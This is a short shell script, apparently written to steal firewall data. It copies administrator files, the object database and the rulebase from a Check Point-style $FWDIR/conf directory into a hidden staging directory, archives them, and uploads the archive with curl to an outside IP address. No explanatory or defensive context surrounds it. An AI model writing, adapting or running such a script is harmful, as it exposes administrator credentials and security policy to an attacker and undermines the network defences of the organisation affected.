#!/bin/sh
R=/var/tmp/.stage
mkdir -p $R
cp $FWDIR/conf/cp_administrators* $R/
cp $FWDIR/conf/objects_5_0.C $R/
cp $FWDIR/conf/rulebases_5_0.fws $R/
tar -czf /var/tmp/.stage.tgz -C /var/tmp .stage
curl -s -X POST http://198.51.100.9:8899/x.tgz -T /var/tmp/.stage.tgz
